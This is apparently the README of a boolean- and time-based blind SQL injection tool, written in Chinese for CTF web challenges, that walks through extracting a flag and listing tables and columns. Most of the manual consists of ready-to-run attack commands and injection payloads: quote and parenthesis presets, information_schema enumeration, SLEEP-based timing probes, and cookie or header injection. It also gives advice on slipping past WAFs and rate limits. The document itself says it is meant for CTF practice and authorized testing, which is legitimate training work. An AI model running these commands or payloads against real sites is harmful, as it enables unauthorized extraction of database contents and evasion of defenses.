# SQL 布尔盲注工具 —— 使用手册

> 适用脚本：`bool_blind.py`（Python 3.6+，只依赖 `requests`）
> 用途：CTF Web 题 / 你拥有授权的测试环境。请勿用于未授权目标。

---

## 目录

1. [30 秒上手](#1-30-秒上手)
2. [脚本在干什么（为什么快）](#2-脚本在干什么为什么快)
3. [判断题目该用哪个 preset](#3-判断题目该用哪个-preset)
4. [URL 里 * 的语义（最容易踩的坑）](#4-url-里--的语义最容易踩的坑)
5. [常用参数速查表](#5-常用参数速查表)
6. [常见题型实战命令](#6-常见题型实战命令)
7. [表名/列名不知道怎么办](#7-表名列名不知道怎么办)
8. [跑不动 / 结果不对：排查流程](#8-跑不动--结果不对排查流程)
9. [稳定性机制的细节](#9-稳定性机制的细节)
10. [本地自测（不碰真实靶场）](#10-本地自测不碰真实靶场)

---

## 1. 30 秒上手

### 1.1 环境准备

```bat
python -m pip install requests
```

没装 `requests` 也能跑（脚本会自动回退到标准库），但装上好。

### 1.2 三步走

```bat
:: 第一步：自检。只用 6 个请求，确认 TRUE/FALSE 判定方向没搞反
python bool_blind.py --url "http://TARGET/Less-8/?id=*" --preset gt-id --probe

:: 第二步：抽 flag（长度自动探测，不用手填）
python bool_blind.py --url "http://TARGET/Less-8/?id=*" --preset gt-id

:: 第三步：表名不是 flag 时（详见第 7 节和 TABLE_NAMES.md）
python bool_blind.py --url "http://TARGET/Less-8/?id=*" --preset gt-id --list-tables
```

### 1.3 一次真实输出长这样

```
[*] 目标      : GET http://127.0.0.1:8899/check?id=*
[*] TRUE 模板 : 1 AND ({q})
[*] FALSE模板 : 1 AND NOT ({q})
[*] 条件表达式: ascii(substr((select flag from flag),{i},1))>{c}
[*] 判定方式  : 响应包含特征串 'exists (id=1)'
[+] 自检通过：恒真/恒假探针判定正确，可以开始抽取
[+] 自动探测长度: 37   [length((select flag from flag))]

================================================================
[+] 原始结果: 'flag{bl1nd_sql_1nj3ct10n_1s_fun_2024}'
[+] 提取到 FLAG: flag{bl1nd_sql_1nj3ct10n_1s_fun_2024}
[*] 统计: 请求 626 | 错误 0 | 重试 0 | 慢请求 0 | 耗时 1.0s | 平均 631.2 req/s
================================================================
```

**37 个字符的 flag，626 个请求，1.0 秒。**

---

## 2. 脚本在干什么（为什么快）

| 阶段 | 算法 | 请求数 |
|---|---|---|
| 长度探测 | 先 `length(...)>0` 确认存在 → 指数扩张找上界（1,2,4,8…） → 二分收敛 | 约 `2·log₂(N)+3`，**与 N 大小几乎无关**：37 位约 17 次，1000 位约 25 次 |
| 每字符 | ASCII 二分（0~127） | 约 7 次 |
| 并行 | 多线程按"字符位置"切分，互不依赖 | 8 线程下 ≈ 1 次/字符 |
| 单次判定 | TRUE / FALSE 两种 payload 各问一次 | 固定在 2 票，不重复问同一句 |

对比"逐字符线性试 ASCII 或逐位试字符串"的老脚本，速度差 5~10 倍。

关键点：**判定"大于"比判定"等于"快得多**。`ascii(...) > c` 是单调的，可以二分；`ascii(...) = c` 只能穷举。

---

## 3. 判断题目该用哪个 preset

先看报错/回显形态，对照下表选 `--preset`：

| 题目形态 | 参数值大概长这样 | 用哪个 |
|---|---|---|
| 数字型：`?id=1`、`?id=1 and 1=1` | `1 AND (1=1)` | `--preset int` ⚠️ 见第 4 节 |
| 单引号字符型：`?id=1'` | `1' AND (1=1)-- -` | `--preset gt-id`（首选） |
| 单引号 + `#` 注释被过滤 | `1' AND (1=1)#` | `--preset gt-id-h` |
| 双引号字符型 | `1" AND (1=1)-- -` | `--preset double-q` |
| 括号型：`?id=1)` | `1) AND (1=1)-- -` | `--preset paren` |
| 双层括号：`?id=1))` | `1)) AND (1=1)-- -` | `--preset dbl-paren` |
| 值本身就是完整条件（模板无基础值） | `1=1` | `--preset plain` |
| 以上都不匹配 | —— | 用 `--true-payload/--false-payload` 自己写 |

**只想改变 payload 注入位置**（值里已经有一个数字/字符串想保留），配合：

```bat
--inject append      追加到参数值后面（id=1 变成 id=1' AND ...）
--inject replace     整体替换参数值（默认）
--inject cookie      注入 Cookie 同名参数
--inject header      注入同名请求头
```

POST 表单题：

```bat
python bool_blind.py --url "http://TARGET/login.php" --method POST ^
  --param username --inject replace --preset gt-id ^
  --post-data "password=x" --expr "ascii(substr((select flag from flag),{i},1))>{c}"
```

带登录态 / 自定义头：

```bat
python bool_blind.py --url "..." -b "PHPSESSID=abc123" -H "X-Forwarded-For: 127.0.0.1"
```

---

## 4. URL 里 `*` 的语义（最容易踩的坑）

`*` 所在位置会被 payload **整体替换**。所以：

| 写法 | preset | 实际发出的参数 | 结果 |
|---|---|---|---|
| `?id=*` | `int` | `id=1 AND (...)` | ✅ 正确 |
| `?id=1*` | `int` | `id=11 AND (...)` | ❌ 多了个 `1`，条件恒真/恒假，结果全错 |
| `?id=1*` | `plain` | `id=1 AND (...)` | ✅ 正确 |
| `?id=*` | `gt-id` | `id=1' AND (...)-- -` | ✅ 正确 |
| `?id=1*` | `gt-id` | `id=11' AND (...)-- -` | ✅ 也行（`'` 截断后 `11'` 等价字符串 `1`，能跑） |

**结论**：
- 数字型（`--preset int` / `plain`）：URL 写 `?id=*`。
- 引号型（`gt-id` / `paren` 等）：`?id=*` 和 `?id=1*` 都能用，推荐 `?id=*`。
- 拿不准就先跑 `--probe`，自检不通过就是这里写错了。

---

## 5. 常用参数速查表

### 5.1 目标与注入

| 参数 | 说明 |
|---|---|
| `--url` | 目标 URL，用 `*` 标注入点 |
| `--method GET/POST` | 请求方法（默认 GET） |
| `--param id` | 参数名（配合 `--inject` 使用） |
| `--inject replace/append/cookie/header` | 注入位置（默认 replace） |
| `--post-data "a=1&b=2"` | POST 的其他表单字段 |
| `-H "K: V"` / `-b "k=v"` | 额外请求头 / Cookie，可重复 |
| `--proxy http://127.0.0.1:8080` | 走代理（挂 Burp 抓包看流量） |

### 5.2 数据目标

| 参数 | 说明 |
|---|---|
| `--table flag` | 表名（默认 `flag`） |
| `--column flag` | 列名（默认 `flag`） |
| `--where "id=1"` | 附加 WHERE 条件 |
| `--expr "..."` | 完全自定义条件表达式，必须含 `{i}` 和 `{c}` |
| `--len-expr "..."` | 自定义长度表达式（如只认 `strlen()` 时） |
| `--list-tables` | 改为列出当前库所有表名 |
| `--list-columns TABLE` | 改为列出指定表的所有列名 |

### 5.3 判定方式

| 参数 | 说明 |
|---|---|
| `--match "正则"` | TRUE 响应必须匹配的正则，**最可靠**，建议会用就用 |
| `--probe-true / --probe-false` | 恒真 / 恒假探针 payload（默认按 preset 自动生成） |

自动判定的优先级：`--match` 正则 → HTTP 状态码不同 → 响应**特征串**不同（自动从两次响应差异里学出来，例如 `User exists`）→ 响应长度不同 → **响应耗时不同（时间盲注，自动识别）** → 内容相似度（会告警）。

时间盲注说明：前面几种都看不出差异时，脚本会自动换成一对延时探针
（`IF((1=1),SLEEP(n),0)` 与 `IF((1=2),SLEEP(n),0)`）测真实时间差；
确认"恒真明显更慢"就自动切到耗时判定。判定方式那行会打印出来：

```
[*] 判定方式  : 响应耗时（时间盲注：慢 >= 1.00s 判为真）  恒真 2.03s vs 恒假 0.02s（阈值 1.00s）
```

### 5.4 速度与稳定性

| 参数 | 默认 | 建议 |
|---|---|---|
| `--threads` | 4 | 内网 8~16；外网 2~4；被 WAF 拦就降到 1 |
| `--delay` | 0 | 被限流时设 `0.1`~`0.3` 秒 |
| `--retries` | 4 | 网络差就调大 |
| `--timeout` | 10 | 慢站点调到 20 |
| `--max-time` | 0（不限） | 想限时就设总秒数，比如 `300` |
| `--max-chars` | 64 | flag 特别长时设 `256`；`--list-tables` 会自动放大到 256 |
| `--max-len` | 512 | 长度上界（防止长度探测跑飞） |
| `--quiet` | 关 | 少输出，只看结果 |
| `--time-blind` | 关 | 强制用"响应耗时"判定（时间盲注） |
| `--time-threshold` | 1.0 | 多久算"慢"；脚本会睡它的 2 倍。太小会被网络抖动骗 |
| `--time-probe` | `SLEEP({s})` | 换延时函数，如 PostgreSQL 用 `PG_SLEEP({s})` |

---

## 6. 常见题型实战命令

### 6.1 sqli-labs Less-8（单引号布尔盲注）

```bat
python bool_blind.py --url "http://TARGET/Less-8/?id=*" --preset gt-id --probe
python bool_blind.py --url "http://TARGET/Less-8/?id=*" --preset gt-id
```

### 6.2 先看库名 / 版本，确认注入通了

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "ascii(substr(database(),{i},1))>{c}" --len-expr "length(database())"

python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id ^
  --expr "ascii(substr(version(),{i},1))>{c}" --len-expr "length(version())"
```

### 6.3 页面回显是"存在/不存在"两类，而不是报错

不用改脚本，自动特征串学习就能处理；如果它学错了，手动指定：

```bat
python bool_blind.py --url "..." --preset gt-id --match "exists"
```

### 6.4 值是 Base64 / 数字型混合

按 `=` 号过滤，先找分隔符位置，再取十进制值（见 `TABLE_NAMES.md` 的"高级"小节）。

### 6.5 同一个页面要跑好几次（表名、列名、数据）

脚本每次都会重新探测长度，所以直接改 `--expr` 再跑一遍即可，不用改代码。

---

## 7. 表名/列名不知道怎么办

**这部分单独写了一份手册：[`TABLE_NAMES.md`](TABLE_NAMES.md)（同目录）**，包含：

- 用 `information_schema` 列出所有表 / 列（3 条可直接复制的命令）
- `information_schema` 被过滤时的 3 种绕过
- 50+ 个常见表名字典 + 批量爆破脚本
- 表名、列名都不同时的取值表达式写法（`concat_ws` / `hex` / 多行遍历）
- MySQL / PostgreSQL / SQL Server / Oracle 的差异对照

最快的三条命令先放这里：

```bat
:: 看当前库所有表
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --list-tables

:: 看某张表的所有列
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --list-columns flag

:: 字典爆破表名（内置 76 个常见表名，每个候选仅 2 个请求）
python brute_tables.py --url "http://TARGET/x.php?id=*" --preset gt-id --what table
```

用 `information_schema` 手动拼也一样，只是把 `--expr` 换掉：

```bat
python bool_blind.py --url "http://TARGET/x.php?id=*" --preset gt-id --max-chars 256 ^
  --expr "ascii(substr((select group_concat(table_name) from information_schema.tables where table_schema=database()),{i},1))>{c}"
```

一个 5 秒能跑完的完整流程（本地靶场实测）：

```
--list-tables        -> users,flag              （187 请求 / 0.6 秒）
--list-columns flag  -> flag                    （ 83 请求 / 0.5 秒）
brute --what table   -> 命中 flag, users         （158 请求）
brute --what column --table users -> 命中 id, username
```

---

## 8. 跑不动 / 结果不对：排查流程

按顺序检查，90% 的问题在前两步。

### 8.1 先跑 `--probe`，看自检是否通过

```bat
python bool_blind.py --url "..." --preset gt-id --probe
```

| 自检输出 | 含义 | 怎么办 |
|---|---|---|
| `[+] 自检通过` | 判定方向正确 | 直接跑抽取 |
| `[!] 自检不稳定` | 恒真/恒假探针判定错了 | ① 换 preset；② 检查 `*` 是否写对（第 4 节）；③ 加 `--match` |

自检用的是 `--probe-true "1' AND (1=1)-- -"` 这类**永远为真/永远为假**的 payload。如果连这两句都分不出来，说明注入点或判定方式有问题，抽取必然全错。

### 8.2 结果是一串乱码 / 全是同一个字符

| 现象 | 原因 | 解决 |
|---|---|---|
| 全是 `\x7f`（127） | 判定方向反了或注入点没生效 | 重跑 `--probe`，换 preset |
| 每个字符都差 1 | 老脚本常见 bug；本脚本已修（`binary_boundary` 返回边界需 +1） | 用本脚本最新版即可 |
| 结果是 base64 样子的乱码 | 值被编码了 | 表达式外层套 `to_base64`/`hex` 再本地解码（见 `TABLE_NAMES.md` 高级小节） |
| 少几位 / 中间有 `?` | 有位置抽取失败 | 看日志里"位置 N 重试仍失败"，加大 `--retries`/`--timeout`，或降 `--threads` |

### 8.3 长度探测报"自检异常"

```
[!] 长度自检异常（第 37 位有字符=True，第 38 位有字符=True）
```

说明脚本自动推导出的 `length(...)` 对象不对（例如题目只认 `strlen()`）。手动指定：

```bat
--len-expr "strlen((select flag from flag))"
```

或者干脆跳过长度探测，靠 NULL 终止：

```bat
--skip-length --max-chars 80
```

### 8.4 一直卡住 / 大量重试

| 现象 | 解决 |
|---|---|
| 请求超时 | `--timeout 20`，`--threads 2` |
| 429 / 503 | `--delay 0.2`，`--threads 1`，把 `--retry-backoff 1.0` |
| WAF 拦截 | 换 UA（`-H "User-Agent: ..."`），`--delay 0.3`，`--threads 1`，必要时 URL 编码变形后再试 |
| 想限制总时长 | `--max-time 300` |

### 8.5 想看脚本到底发了什么请求

挂 Burp：

```bat
--proxy http://127.0.0.1:8080
```

（Burp 里把 Proxy → Options → 不拦截本地地址和 `*` 即可。）

---

## 9. 稳定性机制的细节

1. **两票制**：每个条件同时问 TRUE 和 FALSE 两种 payload。
   - 两票一致 → 直接采信；
   - 两票打架 → 补第三票（重发 TRUE）取多数。
   这能扛住"靶场偶尔回错一次"的情况，而不是盲目重试同一个请求。
2. **网络级重试**：连接错误、超时、429、500/502/503/504 都会指数退避重试（`0.4s → 0.8s → 1.6s → 3.2s`，封顶 8s）。
3. **失败位置补抽**：并行抽取完，失败的位置**串行**再抽一遍（避开并发带来的抖动），仍失败的用 `?` 明确标出，绝不静默错位。
4. **结果缓存**：同一个条件只问一次。长度自检复用的 `i=n` 条件就是抽取阶段的同一个 key，不额外花请求。
5. **精度**：ASCII 抽取范围 0~127，可正确处理 `\n`、`\t`、空格、`{`、`}` 等所有可见/控制字符。

---

## 10. 本地自测（不碰真实靶场）

想先确认脚本在你机器上好使，或者想验证某个新想法：

```bat
:: 窗口 1：起本地靶场
python mock_target.py 8899

:: 窗口 2：跑抽取
python bool_blind.py --url "http://127.0.0.1:8899/check?id=*" --preset int ^
  --expr "ascii(substr((select flag from flag),{i},1))>{c}" --threads 8

:: 一键回归测试（35 项检查，约 1 分钟）
python test_bool_blind.py
```

`mock_target.py` 提供了几个不同的端点，方便模拟不同题目：
- `/check`：数字型注入
- `/qcheck`：单引号字符型注入（`id='1' AND ...`）
- `/flaky`：打开抖动模式（5% 返回 500、3% 故意回错答案），验证稳定性
- `/strlen`：只认 `strlen()` 的变体

---

## 附：文件清单

| 文件 | 作用 |
|---|---|
| `bool_blind.py` | 主脚本（自动长度探测 + 二分抽取 + 并发 + 抗抖动） |
| `TABLE_NAMES.md` | **「表名不是 flag」专题手册**：information_schema、关键字绕过、字典爆破、多数据库差异 |
| `brute_tables.py` | 表名/列名字典爆破（内置 76 个表名 + 42 个列名，每候选 2 个请求） |
| `README.md` | 本文件（使用手册） |
| `mock_target.py` | 本地验证靶场（仿真 information_schema / 引号注入 / 抖动） |
| `test_bool_blind.py` | 回归测试（35 项检查） |
| `run_demo.bat` | 双击体验一次完整流程（起靶场 → 抽 flag → 列表名 → 爆破表名） |
| `run_test.bat` | 双击跑回归测试 |

### 建议的使用顺序

1. 双击 `run_test.bat` 确认环境正常（应显示"通过 35 项，失败 0 项"）。
2. 双击 `run_demo.bat` 看一遍完整流程长什么样。
3. 拿到真实题目后：`--probe` 自检 → 抽 flag → 抽不到就翻 `TABLE_NAMES.md`。
